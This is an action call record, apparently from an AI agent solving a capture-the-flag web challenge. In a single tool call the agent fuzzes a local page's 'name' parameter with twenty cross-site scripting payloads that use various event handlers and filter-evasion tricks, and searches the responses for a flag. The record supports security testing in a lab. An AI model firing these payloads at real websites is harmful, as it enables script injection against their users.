# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"flag","max-body-size":1200,"max-requests":20,"query":{"name":"{{params(p)}}"},"regexp":"flag\\{|Success|success","timeout":10,"url":"http://127.0.0.1:33087/page","variables":{"p":["\u003csvg onload=alert('XSS')\u003e","\u003csvg onload=alert(1)\u003e","\u003csvg onload=alert(document.domain)\u003e","\u003csvg onload=confirm('XSS')\u003e","\u003csvg onload=prompt('XSS')\u003e","\u003csvg onload=alert('XSS') \u003e","\u003csvg onload =alert('XSS')\u003e","\u003csvg\tonload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e","\u003cmarquee onstart=alert('XSS')\u003e","\u003cvideo onloadstart=alert('XSS')\u003e","\u003caudio onloadstart=alert('XSS')\u003e","\u003cselect autofocus onfocus=alert('XSS')\u003e","\u003ctextarea autofocus onfocus=alert('XSS')\u003e","\u003csvg\u003e\u003canimate onbegin=alert('XSS')\u003e","\u003csvg\u003e\u003cset onbegin=alert('XSS')\u003e","\u003cx onmouseover=alert('XSS')\u003ehover","\u003csvg onload=eval(name)\u003e","\u003csvg onload=alert`XSS`\u003e"]}},"identifier":"f4_bruteforce_vectors"}
```

